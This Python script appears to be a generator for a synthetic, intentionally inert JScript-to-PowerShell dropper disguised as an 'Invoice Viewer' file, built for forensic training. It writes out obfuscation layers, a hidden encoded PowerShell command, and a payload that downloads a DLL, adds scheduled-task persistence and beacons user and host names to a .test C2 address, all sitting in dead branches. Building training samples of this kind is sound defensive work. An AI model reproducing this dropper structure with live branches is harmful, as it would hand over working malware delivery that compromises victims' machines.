#!/usr/bin/env python3
"""Generate files/Invoice_Viewer.js: a synthetic, INERT, 4-layer JScript -> PowerShell dropper for DFIR training.

Layer 1  JScript (WSH): junk variables, String.fromCharCode with an offset, reversed + shuffled chunks, array joins.
Layer 2  builds the string `powershell -nop -w hidden -enc <base64 UTF-16LE>` (never executed: dead branch).
Layer 3  PowerShell: [Convert]::FromBase64String + [IO.Compression.GzipStream] on a second blob, then Write-Host only.
Layer 4  final PowerShell payload, plain text, every action inside `if ($false) { }`; only .test domains.

Deterministic: fixed gzip mtime, fixed shuffle seed. stdlib only.
"""
import base64
import gzip
import random
import sys

OUT = sys.argv[1] if len(sys.argv) > 1 else "files/Invoice_Viewer.js"

# ---------------------------------------------------------------- layer 4 (final payload, inert by design)
LAYER4 = r"""# stage-3 implant loader  (SYNTHETIC TRAINING SAMPLE - inert, every action is inside if ($false))
$cfg = @{
    c2  = 'https://cdn-sync.invoice-viewer.test/api/v2/beacon'
    ua  = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; Trident/7.0; rv:11.0) like Gecko InvSync/2.4'
    mtx = 'Global\IVW-7f3a9c21-sync'
    dl  = 'https://cdn-sync.invoice-viewer.test/static/upd.dll'
    out = "$env:APPDATA\Microsoft\Sync\upd.dll"
}
if ($false) {
    $created = $false
    $m = New-Object System.Threading.Mutex($true, $cfg.mtx, [ref]$created)
    if (-not $created) { exit }
    New-Item -ItemType Directory -Force -Path "$env:APPDATA\Microsoft\Sync" | Out-Null
    Invoke-WebRequest -Uri $cfg.dl -UserAgent $cfg.ua -OutFile $cfg.out -UseBasicParsing
    schtasks /create /f /sc onlogon /rl limited /tn "InvSync Update Helper" /tr "rundll32.exe %APPDATA%\Microsoft\Sync\upd.dll,DllRegisterServer"
    rundll32.exe "$env:APPDATA\Microsoft\Sync\upd.dll",DllRegisterServer
    $id = "$env:COMPUTERNAME|$env:USERNAME"
    Invoke-WebRequest -Uri $cfg.c2 -Method Post -UserAgent $cfg.ua -Body $id -UseBasicParsing | Out-Null
}
Write-Host 'training sample: nothing was executed'
"""

# ---------------------------------------------------------------- layer 3 (gzip + base64 unwrapper)
gz = gzip.compress(LAYER4.encode("utf-8"), compresslevel=9, mtime=0)
blob = base64.b64encode(gz).decode()
LAYER3 = (
    "$ErrorActionPreference='SilentlyContinue';"
    f"$q='{blob}';"
    "$ms=New-Object IO.MemoryStream(,[Convert]::FromBase64String($q));"
    "$gs=New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress);"
    "$sr=New-Object IO.StreamReader($gs,[Text.Encoding]::UTF8);"
    "$t=$sr.ReadToEnd();"
    "Write-Host $t"  # a real dropper would IEX here; this sample only prints
)

# ---------------------------------------------------------------- layer 2 (encoded command line)
enc = base64.b64encode(LAYER3.encode("utf-16-le")).decode()

# ---------------------------------------------------------------- layer 1 (JScript obfuscation)
rnd = random.Random(1337)
OFF = 7


def fcc(s):
    """String.fromCharCode with an offset subtracted at runtime."""
    return ",".join(str(ord(c) + OFF) for c in s)


# chunk the base64, reverse each chunk, shuffle order, keep an index array
size = 76
chunks = [enc[i:i + size] for i in range(0, len(enc), size)]
order = list(range(len(chunks)))
rnd.shuffle(order)  # order[k] = original index stored at slot k
slots = [chunks[i][::-1] for i in order]
# idx[j] = slot holding original chunk j
idx = [order.index(j) for j in range(len(chunks))]

junk_names = ["invTotal", "vatRate", "lineItems", "custRef", "pageCount", "renderMode", "pdfScale", "currencyFmt"]
junk = "\n".join(
    f"var {n} = {rnd.randint(1000, 99999)} % {rnd.randint(3, 97)} + \"{rnd.choice(['EUR', 'A4', 'v2', 'ok', 'tmp'])}\";"
    for n in junk_names
)

slot_lines = ",\n    ".join(f'"{s}"' for s in slots)

js = f"""// Invoice Viewer 3.2 - document rendering helper
// (c) Invoice Viewer Software. Do not modify.
{junk}
var _0xk = {OFF};
function _0xd(a) {{ var r = ""; for (var i = 0; i < a.length; i++) {{ r += String.fromCharCode(a[i] - _0xk); }} return r; }}
function _0xr(s) {{ return s.split("").reverse().join(""); }}
function _0xpad(n) {{ var z = 0; for (var i = 0; i < n * 3; i++) {{ z = (z ^ i) & 0xff; }} return z; }}
var _0xp = [
    {slot_lines}
];
var _0xi = [{",".join(str(i) for i in idx)}];
var lineCheck = _0xpad(lineItems.length) + pageCount.length;
var _0xa = _0xd([{fcc("powershell")}]);
var _0xb = _0xr("{(" -nop -w hidden -enc ")[::-1]}");
var _0xc = [];
for (var j = 0; j < _0xi.length; j++) {{ _0xc.push(_0xr(_0xp[_0xi[j]])); }}
var _0xcmd = [_0xa, _0xb, _0xc.join("")].join("");
var _0xs = _0xd([{fcc("WScript.Shell")}]);
var renderOk = (lineCheck >= 0) ? "ready" : currencyFmt;
// training sample: the launch branch below is dead code (1 > 2 is never true); the command line is only built as a string
if (1 > 2) {{
    var _0xo = new ActiveXObject(_0xs);
    _0xo[_0xd([{fcc("Run")}])](_0xcmd, 0, false);
}}
var _0xdone = renderOk + invTotal + vatRate + custRef + renderMode + pdfScale;
"""

with open(OUT, "w", newline="\r\n") as f:
    f.write(js)
print(f"wrote {OUT}: {len(js)} chars, {len(chunks)} chunks, layer3 {len(LAYER3)} chars, gzip {len(gz)} bytes")
